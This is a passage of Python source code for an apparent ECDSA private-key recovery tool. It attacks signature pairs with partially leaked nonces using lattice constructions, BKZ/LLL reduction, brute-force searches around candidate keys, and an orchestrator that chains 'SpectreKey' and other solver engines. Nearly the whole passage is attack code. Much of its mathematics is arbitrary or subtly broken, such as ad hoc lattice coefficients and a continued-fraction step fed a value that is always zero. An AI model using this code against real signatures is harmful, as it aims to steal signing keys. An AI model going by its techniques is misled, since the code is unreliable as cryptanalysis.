                for j in range(start, end):
                    if j != i and j != 0:
                        M[i, j] = int(delta_z * scale * ((i*j) % 100 + 1))
        for i in range(num_blocks * block_size, dim):
            if i > 0:
                M[i, 0] = int(delta_r * scale)
                M[i, i] = int(bound)
        return M

    @staticmethod
    def build_kronecker_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        size_A = int(math.sqrt(dim))
        size_B = dim // size_A
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        def kronecker_idx(a, b, sa, sb):
            return a * sb + b
        for i in range(dim):
            if i == 0:
                continue
            ia, ib = divmod(i, size_B)
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
                ja, jb = divmod(j, size_B)
                if i != j:
                    factor = ((ia+1)*(ja+1) + (ib+1)*(jb+1)) % 100 + 1
                    M[i, j] = int(delta_z * scale * factor)
        return M

class AdaptiveLatticeReductionEngine:
    @staticmethod
    def reduction_with_config(M, dim, config):
        block_size = config.get('block_size', min(40, dim))
        max_loops = config.get('max_loops', 10)
        flags = config.get('flags', BKZ.AUTO_ABORT)
        strategies = config.get('strategies', BKZ.DEFAULT_STRATEGY)
        try:
            par = BKZ.Param(block_size=block_size, max_loops=max_loops, strategies=strategies, flags=flags)
            BKZ.reduction(M, par)
            return True
        except Exception:
            return False

    @staticmethod
    def multi_config_reduction(M, dim, configs):
        best_quality = -1
        best_M = None
        for config in configs:
            M_copy = IntegerMatrix(dim, dim)
            for i in range(dim):
                for j in range(dim):
                    M_copy[i, j] = int(M[i, j])
            if AdaptiveLatticeReductionEngine.reduction_with_config(M_copy, dim, config):
                quality = LatticeQualityMetrics.reduction_quality_score(M_copy, dim)
                if quality > best_quality:
                    best_quality = quality
                    best_M = M_copy
        if best_M is not None:
            for i in range(dim):
                for j in range(dim):
                    M[i, j] = int(best_M[i, j])
            return True
        return False

    @staticmethod
    def generate_configs(dim):
        configs = []
        for block in [20, 30, 40, 50, 60]:
            for loops in [5, 10, 20]:
                for flag_combo in [BKZ.AUTO_ABORT, BKZ.MAX_LOOPS, BKZ.VERBOSE]:
                    configs.append({
                        'block_size': min(block, dim),
                        'max_loops': loops,
                        'flags': flag_combo,
                        'strategies': BKZ.DEFAULT_STRATEGY
                    })
        return configs

    @staticmethod
    def progressive_multistage_reduction(M, dim, stages=None):
        if stages is None:
            stages = [
                {'block_size': 10, 'max_loops': 5},
                {'block_size': 20, 'max_loops': 8},
                {'block_size': 30, 'max_loops': 12},
                {'block_size': 40, 'max_loops': 15},
                {'block_size': 50, 'max_loops': 10},
                {'block_size': 60, 'max_loops': 8},
            ]
        for stage in stages:
            if stage['block_size'] > dim:
                stage['block_size'] = dim
            if not AdaptiveLatticeReductionEngine.reduction_with_config(M, dim, stage):
                try:
                    LLL.reduction(M)
                except Exception:
                    pass
        return M

    @staticmethod
    def iterative_deep_refinement(M, dim, iterations=5):
        for iteration in range(iterations):
            for depth in range(2, min(8, dim)):
                for i in range(dim - depth):
                    try:
                        sub_M = IntegerMatrix(depth, M.ncols)
                        for r in range(depth):
                            for c in range(M.ncols):
                                sub_M[r, c] = int(M[i + r, c])
                        BKZ.reduction(sub_M, BKZ.Param(block_size=min(depth, 40), max_loops=5, strategies=BKZ.DEFAULT_STRATEGY, flags=BKZ.AUTO_ABORT))
                        for r in range(depth):
                            for c in range(M.ncols):
                                M[i + r, c] = int(sub_M[r, c])
                    except Exception:
                        continue
            try:
                LLL.reduction(M)
            except Exception:
                pass
        return M

    @staticmethod
    def randomized_restart_reduction(M, dim, num_restarts=5):
        import random
        best_M = None
        best_quality = -1
        for restart in range(num_restarts):
            M_copy = IntegerMatrix(dim, dim)
            for i in range(dim):
                for j in range(dim):
                    M_copy[i, j] = int(M[i, j])
            if restart > 0:
                for _ in range(dim):
                    src = random.randint(0, dim-1)
                    dst = random.randint(0, dim-1)
                    if src != dst:
                        coeff = random.choice([-2, -1, 1, 2])
                        for c in range(dim):
                            M_copy[dst, c] = int(M_copy[dst, c]) + coeff * int(M_copy[src, c])
            stages = [
                {'block_size': min(15, dim), 'max_loops': 5},
                {'block_size': min(30, dim), 'max_loops': 8},
                {'block_size': min(45, dim), 'max_loops': 6},
            ]
            AdaptiveLatticeReductionEngine.progressive_multistage_reduction(M_copy, dim, stages)
            quality = LatticeQualityMetrics.reduction_quality_score(M_copy, dim)
            if quality > best_quality:
                best_quality = quality
                best_M = M_copy
        if best_M is not None:
            for i in range(dim):
                for j in range(dim):
                    M[i, j] = int(best_M[i, j])
        return M

    @staticmethod
    def adaptive_block_growth(M, dim, initial_block=10, target_quality=0.85):
        current_block = initial_block
        iteration = 0
        max_iterations = 50
        while current_block <= min(dim, 120) and iteration < max_iterations:
            iteration += 1
            config = {
                'block_size': current_block,
                'max_loops': min(current_block, 20),
                'strategies': BKZ.DEFAULT_STRATEGY,
                'flags': BKZ.AUTO_ABORT
            }
            AdaptiveLatticeReductionEngine.reduction_with_config(M, dim, config)
            quality = LatticeQualityMetrics.reduction_quality_score(M, dim)
            if quality >= target_quality:
                break
            if quality < 0.3:
                current_block += 2
            elif quality < 0.6:
                current_block += 5
            elif quality < 0.8:
                current_block += 8
            else:
                current_block += 10
        return M

class LatticeBasisEnhancer:
    @staticmethod
    def orthogonalize_basis(M, dim):
        G = GSO.Mat(M); G.update_gso()
        for i in range(dim):
            for j in range(i):
                mu = G.get_mu(i, j)
                if abs(mu) > 0.5:
                    q = round(mu)
                    for c in range(M.ncols):
                        M[i, c] = int(M[i, c]) - q * int(M[j, c])
                    G = GSO.Mat(M); G.update_gso()
        return M

    @staticmethod
    def balance_basis(M, dim):
        for _ in range(3):
            for i in range(dim):
                for j in range(i+1, dim):
                    dot = sum(int(M[i, c]) * int(M[j, c]) for c in range(M.ncols))
                    norm_j_sq = sum(int(M[j, c])**2 for c in range(M.ncols))
                    if norm_j_sq > 0:
                        mu = round(dot / norm_j_sq)
                        if mu != 0:
                            for c in range(M.ncols):
                                M[i, c] = int(M[i, c]) - mu * int(M[j, c])
        return M

    @staticmethod
    def insert_short_vectors(M, dim, short_vectors):
        for vec in short_vectors:
            if len(vec) >= M.ncols:
                norm_sq = sum(v*v for v in vec)
                if norm_sq > 0:
                    max_idx = max(range(dim), key=lambda i: sum(int(M[i, c])**2 for c in range(M.ncols)))
                    for c in range(M.ncols):
                        M[max_idx, c] = int(vec[c])
        return M

    @staticmethod
    def perturb_and_reduce(M, dim, perturbation_count=10):
        import random
        best_M = None
        best_quality = -1
        for _ in range(perturbation_count):
            M_copy = IntegerMatrix(dim, dim)
            for i in range(dim):
                for j in range(dim):
                    M_copy[i, j] = int(M[i, j])
            for _ in range(random.randint(1, 5)):
                i = random.randint(0, dim-1)
                j = random.randint(0, dim-1)
                if i != j:
                    coeff = random.choice([-3, -2, -1, 1, 2, 3])
                    for c in range(dim):
                        M_copy[i, c] = int(M_copy[i, c]) + coeff * int(M_copy[j, c])
            try:
                LLL.reduction(M_copy)
                quality = LatticeQualityMetrics.reduction_quality_score(M_copy, dim)
                if quality > best_quality:
                    best_quality = quality
                    best_M = M_copy
            except Exception:
                continue
        if best_M is not None:
            for i in range(dim):
                for j in range(dim):
                    M[i, j] = int(best_M[i, j])
        return M

class MultiDimensionalLatticeSolver:
    @staticmethod
    def solve_across_dimensions(solver, cluster, mask, known_k_val, dims=None):
        import math
        if dims is None:
            known_bits = bin(mask).count('1')
            base_dim = max(20, known_bits // 2)
            dims = [base_dim, base_dim + 10, base_dim + 20, base_dim + 30]
            dims = [d for d in dims if d <= 246]
        s1, s2 = cluster
        delta_z = (s1.z - s2.z) % N
        delta_r = (s1.r - s2.r) % N
        if delta_r == 0:
            return None
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        constructors = [
            AdvancedLatticeConstructor.build_ntru_ecdsa_lattice,
            AdvancedLatticeConstructor.build_circulant_ecdsa_lattice,
            AdvancedLatticeConstructor.build_toeplitz_ecdsa_lattice,
            AdvancedLatticeConstructor.build_hankel_ecdsa_lattice,
            AdvancedLatticeConstructor.build_banded_ecdsa_lattice,
            AdvancedLatticeConstructor.build_block_diagonal_ecdsa_lattice,
        ]
        for dim in dims:
            for constructor in constructors:
                try:
                    M = constructor(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_k_val, dim, bound)
                    M = LatticePreconditioner.full_precondition(M, dim, bound)
                    M = AdaptiveLatticeReductionEngine.progressive_multistage_reduction(M, dim)
                    M = AdaptiveLatticeReductionEngine.iterative_deep_refinement(M, dim)
                    for i in range(min(dim, 30)):
                        for j in range(min(dim, 15)):
                            d_cand = abs(int(M[i, j])) % N
                            if 0 < d_cand < N:
                                if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                    return d_cand
                                for offset in [1, 2, 4, 8, 16, 32, 64, 128, 256, 512, 1024, 2048, 4096]:
                                    if solver.verifier.check_key((d_cand + offset) % N, sig=cluster[0], full_k=None):
                                        return (d_cand + offset) % N
                                    if solver.verifier.check_key((d_cand - offset) % N, sig=cluster[0], full_k=None):
                                        return (d_cand - offset) % N
                except Exception:
                    continue
        return None

    @staticmethod
    def solve_with_constructors(solver, cluster, mask, known_k_val):
        constructors = [
            AdvancedLatticeConstructor.build_ntru_ecdsa_lattice,
            AdvancedLatticeConstructor.build_circulant_ecdsa_lattice,
            AdvancedLatticeConstructor.build_toeplitz_ecdsa_lattice,
            AdvancedLatticeConstructor.build_hankel_ecdsa_lattice,
            AdvancedLatticeConstructor.build_vandermonde_ecdsa_lattice,
            AdvancedLatticeConstructor.build_cauchy_ecdsa_lattice,
            AdvancedLatticeConstructor.build_hadamard_ecdsa_lattice,
            AdvancedLatticeConstructor.build_banded_ecdsa_lattice,
            AdvancedLatticeConstructor.build_sparse_ecdsa_lattice,
            AdvancedLatticeConstructor.build_block_diagonal_ecdsa_lattice,
            AdvancedLatticeConstructor.build_kronecker_ecdsa_lattice,
        ]
        for constructor in constructors:
            try:
                result = MultiDimensionalLatticeSolver._try_constructor(
                    solver, cluster, mask, known_k_val, constructor
                )
                if result:
                    return result
            except Exception:
                continue
        return None

    @staticmethod
    def _try_constructor(solver, cluster, mask, known_k_val, constructor):
        import math
        s1, s2 = cluster
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        for dim in [30, 40, 50, 60, 80, 100, 124, 150, 200]:
            try:
                M = constructor(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_k_val, dim, bound)
                M = LatticePreconditioner.full_precondition(M, dim, bound)
                configs = AdaptiveLatticeReductionEngine.generate_configs(dim)
                AdaptiveLatticeReductionEngine.multi_config_reduction(M, dim, configs[:5])
                for i in range(min(dim, 40)):
                    for j in range(min(dim, 20)):
                        d_cand = abs(int(M[i, j])) % N
                        if 0 < d_cand < N:
                            if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return d_cand
                for i in range(min(dim, 20)):
                    for j in range(min(dim, 10)):
                        d_cand = abs(int(M[i, j])) % N
                        for offset in range(1, 10000):
                            if solver.verifier.check_key((d_cand + offset) % N, sig=cluster[0], full_k=None):
                                return (d_cand + offset) % N
                            if solver.verifier.check_key((d_cand - offset) % N, sig=cluster[0], full_k=None):
                                return (d_cand - offset) % N
            except Exception:
                continue
        return None

class AdvancedNeighborSearchEngine:
    @staticmethod
    def exponential_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, max_range=1000000):
        try:
            delta_z = (z1 - z2) % N_val
            delta_r = (r1 - r2) % N_val
            if delta_r == 0:
                return None
            center = ((z2 - z1) * pow(delta_r, -1, N_val)) % N_val
        except Exception:
            return None
        for step in [1, 2, 4, 8, 16, 32, 64, 128, 256, 512, 1024, 2048, 4096, 8192]:
            for offset in range(step, max_range, step * 2):
                for direction in [1, -1]:
                    test = (center + direction * offset) % N_val
                    if verifier.check_key(test, sig=cluster[0], full_k=None):
                        return test
                if step > 1:
                    for fine in range(offset - step + 1, offset):
                        for direction in [1, -1]:
                            test = (center + direction * fine) % N_val
                            if verifier.check_key(test, sig=cluster[0], full_k=None):
                                return test
        return None

    @staticmethod
    def fibonacci_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, max_range=1000000):
        try:
            delta_z = (z1 - z2) % N_val
            delta_r = (r1 - r2) % N_val
            if delta_r == 0:
                return None
            center = ((z2 - z1) * pow(delta_r, -1, N_val)) % N_val
        except Exception:
            return None
        fibs = [1, 1, 2, 3, 5, 8, 13, 21, 34, 55, 89, 144, 233, 377, 610, 987, 1597, 2584, 4181, 6765, 10946, 17711, 28657, 46368, 75025, 121393, 196418, 317811, 514229, 832040]
        for fib in fibs:
            if fib > max_range:
                break
            for direction in [1, -1]:
                test = (center + direction * fib) % N_val
                if verifier.check_key(test, sig=cluster[0], full_k=None):
                    return test
            for inner_fib in fibs:
                if inner_fib >= fib:
                    break
                for direction in [1, -1]:
                    test = (center + direction * (fib + inner_fib)) % N_val
                    if verifier.check_key(test, sig=cluster[0], full_k=None):
                        return test
                    test = (center + direction * (fib - inner_fib)) % N_val
                    if verifier.check_key(test, sig=cluster[0], full_k=None):
                        return test
        return None

    @staticmethod
    def pattern_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, step_sizes=None):
        try:
            delta_z = (z1 - z2) % N_val
            delta_r = (r1 - r2) % N_val
            if delta_r == 0:
                return None
            center = ((z2 - z1) * pow(delta_r, -1, N_val)) % N_val
        except Exception:
            return None
        if step_sizes is None:
            step_sizes = [1, 2, 5, 10, 20, 50, 100, 200, 500, 1000, 2000, 5000, 10000, 20000, 50000, 100000]
        current = center
        if verifier.check_key(current, sig=cluster[0], full_k=None):
            return current
        for step in step_sizes:
            improved = True
            while improved:
                improved = False
                for direction in [1, -1]:
                    test = (current + direction * step) % N_val
                    if verifier.check_key(test, sig=cluster[0], full_k=None):
                        return test
                    for fine in range(1, step):
                        fine_test = (current + direction * fine) % N_val
                        if verifier.check_key(fine_test, sig=cluster[0], full_k=None):
                            return fine_test
        return None

class ParallelLatticeSolverEngine:
    @staticmethod
    def solve_parallel_dimensions(solver, cluster, mask, known_k_val, dims, timeout=60):
        import multiprocessing, time
        def solve_dim(dim):
            try:
                return MultiDimensionalLatticeSolver._try_constructor(
                    solver, cluster, mask, known_k_val,
                    AdvancedLatticeConstructor.build_ntru_ecdsa_lattice
                )
            except Exception:
                return None
        with ThreadPoolExecutor(max_workers=min(len(dims), max(1, multiprocessing.cpu_count()-1))) as executor:
            results = list(executor.map(solve_dim, dims))
        for result in results:
            if result:
                return result
        return None

    @staticmethod
    def solve_parallel_constructors(solver, cluster, mask, known_k_val, constructors):
        import multiprocessing
        def solve_constructor(constructor):
            try:
                return MultiDimensionalLatticeSolver._try_constructor(
                    solver, cluster, mask, known_k_val, constructor
                )
            except Exception:
                return None
        with ThreadPoolExecutor(max_workers=min(len(constructors), max(1, multiprocessing.cpu_count()-1))) as executor:
            results = list(executor.map(solve_constructor, constructors))
        for result in results:
            if result:
                return result
        return None

class MultiSignatureLatticeBuilder:
    @staticmethod
    def build_pairwise_lattice(signatures, mask, known_val, N_val, dim_per_pair=10):
        import math
        n = len(signatures)
        if n < 2:
            return None
        pairs = [(i, j) for i in range(n) for j in range(i+1, n)]
        total_dim = min(len(pairs) * dim_per_pair + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(total_dim, total_dim)
        M[0, 0] = int(N_val * scale)
        row = 1
        for idx, (i, j) in enumerate(pairs):
            if row >= total_dim:
                break
            s1, s2 = signatures[i], signatures[j]
            delta_z = (s1.z - s2.z) % N_val
            delta_r = (s1.r - s2.r) % N_val
            end_row = min(row + dim_per_pair, total_dim)
            for r in range(row, end_row):
                M[r, 0] = int(delta_r * scale)
                M[r, r] = int(bound)
                if r + 1 < end_row and r + 1 < total_dim:
                    M[r, r+1] = int(delta_z * scale)
            row = end_row
        return M

    @staticmethod
    def build_chain_lattice(signatures, mask, known_val, N_val):
        import math
        n = len(signatures)
        dim = min(n + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        for i in range(1, min(n, dim)):
            s1, s2 = signatures[i-1], signatures[i % n]
            delta_z = (s1.z - s2.z) % N_val
            delta_r = (s1.r - s2.r) % N_val
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i + 1 < dim:
                M[i, i+1] = int(delta_z * scale)
        return M

    @staticmethod
    def build_cycle_lattice(signatures, mask, known_val, N_val):
        import math
        n = len(signatures)
        dim = min(n + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            s1 = signatures[(i-1) % n]
            s2 = signatures[i % n]
            delta_z = (s1.z - s2.z) % N_val
            delta_r = (s1.r - s2.r) % N_val
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            next_idx = ((i % (dim-1)) + 1)
            if next_idx < dim:
                M[i, next_idx] = int(delta_z * scale)
        M[dim-1, 1] = int(scale)
        return M

    @staticmethod
    def build_star_lattice(signatures, mask, known_val, N_val, center_idx=0):
        import math
        n = len(signatures)
        dim = min(n + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        center = signatures[center_idx % n]
        for i in range(1, dim):
            sig = signatures[i % n]
            if i == center_idx + 1:
                continue
            delta_z = (center.z - sig.z) % N_val
            delta_r = (center.r - sig.r) % N_val
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            M[i, (center_idx + 1) % dim] = int(delta_z * scale)
        return M

    @staticmethod
    def build_complete_graph_lattice(signatures, mask, known_val, N_val):
        import math
        n = len(signatures)
        pairs = n * (n - 1) // 2
        dim = min(pairs + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        row = 1
        for i in range(n):
            for j in range(i+1, n):
                if row >= dim:
                    break
                s1, s2 = signatures[i], signatures[j]
                delta_z = (s1.z - s2.z) % N_val
                delta_r = (s1.r - s2.r) % N_val
                M[row, 0] = int(delta_r * scale)
                M[row, row] = int(bound)
                M[row, min(row+1, dim-1)] = int(delta_z * scale)
                row += 1
        return M

class ExtendedDiophantineSolver:
    @staticmethod
    def continued_fraction_approximation(target, max_terms=200):
        terms = []
        current = float(target)
        for _ in range(max_terms):
            a = int(current)
            terms.append(a)
            frac = current - a
            if frac < 1e-20:
                break
            current = 1.0 / frac
        convergents = []
        p_prev, p_curr = 0, 1
        q_prev, q_curr = 1, 0
        for a in terms:
            p_new = a * p_curr + p_prev
            q_new = a * q_curr + q_prev
            if q_new > 0:
                convergents.append((p_new, q_new, p_new / q_new))
            p_prev, p_curr = p_curr, p_new
            q_prev, q_curr = q_curr, q_new
        return convergents

    @staticmethod
    def simultaneous_approximation(alphas, Q):
        n = len(alphas)
        dim = n + 1
        M = IntegerMatrix(dim, dim)
        M[0, 0] = 1
        for i in range(n):
            M[0, i + 1] = int(alphas[i] * Q)
        for i in range(n):
            M[i + 1, i + 1] = Q
        LLL.reduction(M)
        q = abs(int(M[0, 0]))
        if q == 0:
            q = 1
        approximations = []
        for i in range(n):
            p_i = int(M[0, i + 1])
            approximations.append((q, p_i, abs(q * alphas[i] - p_i)))
        return approximations

    @staticmethod
    def best_approximation_ecdsa(s1, s2, z1, z2, r1, r2, N_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        target = (delta_z * pow(delta_r, -1, N_val)) % N_val
        normalized = target // N_val
        convergents = ExtendedDiophantineSolver.continued_fraction_approximation(normalized, 500)
        candidates = []
        for p, q, approx in convergents:
            if 0 < q < N_val and math.gcd(q, N_val) == 1:
                d = (p * pow(q, -1, N_val)) % N_val
                if 0 < d < N_val:
                    candidates.append(d)
        return candidates if candidates else None

class AdvancedCoppersmithEngine:
    @staticmethod
    def build_univariate_polynomial_lattice(coeffs, N_val, bound, degree, dim):
        M = IntegerMatrix(dim, dim)
        for i in range(dim - degree):
            for j in range(degree + 1):
                if i + j < dim and j < len(coeffs):
                    M[i, i + j] = int(coeffs[j] * (bound ** j) * (N_val ** i))
        for j in range(dim):
            M[dim - 1, j] = int(bound ** j)
        for i in range(dim):
            if M[i, i] == 0:
                M[i, i] = int(N_val)
        return M

    @staticmethod
    def moduli_coppersmith(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, moduli):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        unknown_bits = 256 - bin(mask).count('1')
        if unknown_bits <= 0:
            return None
        bound_val = int(N_val ** (1/3))
        all_candidates = set()
        for mod in moduli:
            try:
                M = AdvancedCoppersmithEngine.build_univariate_polynomial_lattice(
                    [int(delta_r % mod), int(delta_z % mod), 0, 1],
                    mod, bound_val, 3, 8
                )
                LLL.reduction(M)
                for i in range(M.nrows):
                    d_cand = int(M[i, 1]) % N_val
                    if d_cand > 0 and d_cand < N_val:
                        all_candidates.add(d_cand)
            except Exception:
                continue
        return list(all_candidates) if all_candidates else None

    @staticmethod
    def multi_moduli_solve(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        moduli = [2**16, 2**20, 2**24, 2**28, 3**10, 5**8, 7**6, 11**5, 13**5, 17**4, 19**4, 23**4, 29**3, 31**3, 37**3, 41**3, 43**3, 47**3]
        return AdvancedCoppersmithEngine.moduli_coppersmith(
            s1, s2, z1, z2, r1, r2, N_val, mask, known_val, moduli
        )

class ExtendedHenselLifter:
    @staticmethod
    def multi_prime_lift(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, primes):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return []
        solutions = []
        for p in primes:
            try:
                base_solutions = []
                for d_mod_p in range(p):
                    lhs = (delta_r * d_mod_p - delta_z) % p
                    if lhs == 0:
                        base_solutions.append(d_mod_p)
                for a0 in base_solutions:
                    a = a0
                    valid = True
                    for lift_power in range(1, 6):
                        pk = p ** lift_power
                        f_val = (delta_r * a - delta_z) % pk
                        f_deriv = delta_r % pk
                        try:
                            inv_deriv = pow(int(f_deriv), -1, pk)
                            correction = (f_val * inv_deriv) % pk
                            a = (a - correction) % pk
                        except (ValueError, ZeroDivisionError):
                            valid = False
                            break
                    if valid:
                        solutions.append(a)
            except Exception:
                continue
        return solutions

    @staticmethod
    def smooth_number_lift(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        primes = [2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47, 53, 59, 61, 67, 71]
        return ExtendedHenselLifter.multi_prime_lift(
            s1, s2, z1, z2, r1, r2, N_val, mask, known_val, primes
        )

class AdvancedCRISPSEngine:
    @staticmethod
    def adaptive_crissp(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, max_iterations=2000000):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        known_bits_count = bin(mask).count('1')
        expected_matches = known_bits_count
        z_score = 1.96
        margin = z_score * math.sqrt(expected_matches * 0.25)
        best_d = None
        best_score = float('inf')
        for iteration in range(max_iterations):
            if iteration < max_iterations * 0.05:
                radius = N_val // 500
            elif iteration < max_iterations * 0.2:
                radius = N_val // 50
            elif iteration < max_iterations * 0.5:
                radius = N_val // 5
            else:
                radius = N_val // 2
            std_dev = max(1, radius // 3)
            offset = int(random.gauss(0, std_dev))
            d_candidate = (d_approx + offset) % N_val
            inv_s1 = pow(s1, -1, N_val)
            inv_s2 = pow(s2, -1, N_val)
            k1 = (z1 * inv_s1 + d_candidate * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d_candidate * r2 * inv_s2) % N_val
            match1 = bin((k1 & mask) ^ known_val).count('1')
            match2 = bin((k2 & mask) ^ known_val).count('1')
            score = match1 + match2
            if score < best_score:
                best_score = score
                best_d = d_candidate
            if score < expected_matches * 0.1:
                return d_candidate
        return best_d

class AdvancedBayesianEngine:
    @staticmethod
    def gaussian_posterior(signatures, mask, known_val, N_val, num_samples=50000):
        import math, random
        samples = []
        for sig in signatures:
            try:
                inv_s = pow(sig.s, -1, N_val)
                k = (sig.z * inv_s) % N_val
                d_approx = ((sig.s * known_val - sig.z) * pow(sig.r, -1, N_val)) % N_val
                samples.append(d_approx)
            except Exception:
                continue
        if not samples:
            return []
        mean = sum(samples) / len(samples)
        variance = sum((s - mean)**2 for s in samples) / max(len(samples), 1)
        std_dev = math.sqrt(max(variance, 1))
        candidates = []
        for _ in range(num_samples):
            d = int(random.gauss(mean, std_dev)) % N_val
            if d > 0 and d < N_val:
                candidates.append(d)
        return candidates

    @staticmethod
    def mixture_model_posterior(signatures, mask, known_val, N_val, num_components=3):
        import math, random
        all_samples = []
        for sig in signatures:
            try:
                inv_s = pow(sig.s, -1, N_val)
                d_approx = ((sig.s * known_val - sig.z) * pow(sig.r, -1, N_val)) % N_val
                all_samples.append(d_approx)
            except Exception:
                continue
        if not all_samples:
            return []
        means = [all_samples[i % len(all_samples)] for i in range(num_components)]
        std_devs = [N_val // (10 * (i+1)) for i in range(num_components)]
        weights = [1.0/num_components] * num_components
        candidates = []
        for _ in range(20000):
            component = random.choices(range(num_components), weights=weights)[0]
            d = int(random.gauss(means[component], std_devs[component])) % N_val
            if 0 < d < N_val:
                candidates.append(d)
        return candidates

class ProblemClassifier:
    @staticmethod
    def classify(signatures, mask, known_val):
        known_bits = bin(mask).count('1')
        unknown_bits = 256 - known_bits
        n = len(signatures)
        leakage_type = 'unknown'
        if mask & 0xFFFFFFFFFFFFFFFF == 0xFFFFFFFFFFFFFFFF:
            leakage_type = 'lsb_64'
        elif mask >> 192 == 0xFFFFFFFFFFFFFFFF:
            leakage_type = 'msb_64'
        elif (mask & 0xFFFFFFFF) == 0xFFFFFFFF:
            leakage_type = 'lsb_32'
        elif mask >> 224 == 0xFFFFFFFF:
            leakage_type = 'msb_32'
        elif known_bits > 200:
            leakage_type = 'dense_high'
        elif known_bits > 150:
            leakage_type = 'dense_medium'
        elif known_bits > 100:
            leakage_type = 'sparse_medium'
        else:
            leakage_type = 'sparse_low'
        difficulty = 'easy' if known_bits >= 220 else 'medium' if known_bits >= 170 else 'hard' if known_bits >= 120 else 'extreme'
        return {
            'known_bits': known_bits,
            'unknown_bits': unknown_bits,
            'num_signatures': n,
            'leakage_type': leakage_type,
            'difficulty': difficulty,
            'recommend_bkz': known_bits < 240,
            'recommend_coppersmith': known_bits < 200,
            'recommend_hensel': known_bits < 180,
            'recommend_crissp': known_bits < 160 and n == 2,
            'recommend_bayesian': known_bits < 140,
            'recommend_parallel': n >= 3,
            'recommend_multisig': n >= 5,
            'recommend_slide_reduction': difficulty in ['hard', 'extreme'],
            'recommend_number_theoretic': difficulty == 'extreme',
            'recommend_collision_search': difficulty == 'extreme' and n == 2,
            'recommend_learning_augmented': difficulty in ['hard', 'extreme'],
        }

    @staticmethod
    def select_strategy_chain(classification):
        chain = []
        chain.append('SpectreKey')
        if classification.get('recommend_number_theoretic'):
            chain.append('NumberTheoreticEngine')
        if classification.get('recommend_collision_search'):
            chain.append('ParallelCollisionEngine')
        if classification.get('recommend_slide_reduction'):
            chain.append('SlideReductionEngine')
        if classification.get('recommend_hensel'):
            chain.append('HenselLifter')
        if classification.get('recommend_coppersmith'):
            chain.append('CoppersmithSolver')
        if classification.get('recommend_crissp'):
            chain.append('CRISPPSolver')
        if classification.get('recommend_bayesian'):
            chain.append('BayesianInferenceEngine')
        if classification.get('recommend_learning_augmented'):
            chain.append('LearningAugmentedSearch')
        if classification.get('recommend_multisig'):
            chain.append('MultiSignatureFusionEngine')
        chain.append('AdaptiveStrategyPipeline')
        chain.append('ExtendedSearchEngine')
        return chain

class StrategyOrchestrator:
    @staticmethod
    def execute_strategy_chain(solver, cluster, mask, known_val, chain=None):
        if chain is None:
            classification = ProblemClassifier.classify(cluster, mask, known_val)
            chain = ProblemClassifier.select_strategy_chain(classification)
        all_candidates = set()
        for strategy_name in chain:
            if not isinstance(strategy_name, str):
                continue
            try:
                if strategy_name == 'SpectreKey':
                    for kv in [known_val, (-known_val) % N]:
                        result = solver.SpectreKey(cluster, mask, kv)
                        if result:
                            return result
                elif strategy_name == 'NumberTheoreticEngine':
                    for kv in [known_val, (-known_val) % N]:
                        result = NumberTheoreticEngine.number_theoretic_solve(solver, cluster, mask, kv)
                        if result and solver.verifier.check_key(result, sig=cluster[0], full_k=None):
                            return result
                elif strategy_name == 'ParallelCollisionEngine':
                    for kv in [known_val, (-known_val) % N]:
                        result = ParallelCollisionEngine.solve_parallel_collision(solver, cluster, mask, kv)
                        if result:
                            return result
                elif strategy_name == 'SlideReductionEngine':
                    for kv in [known_val, (-known_val) % N]:
                        result = SlideReductionEngine.solve_with_slide_reduction(solver, cluster, mask, kv)
                        if result:
                            return result
                elif strategy_name == 'HenselLifter':
                    for kv in [known_val, (-known_val) % N]:
                        s1, s2 = cluster
                        solutions = HenselLifter.lift_ecdsa_solution(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, kv, max_lift=12)
                        for d_cand in solutions:
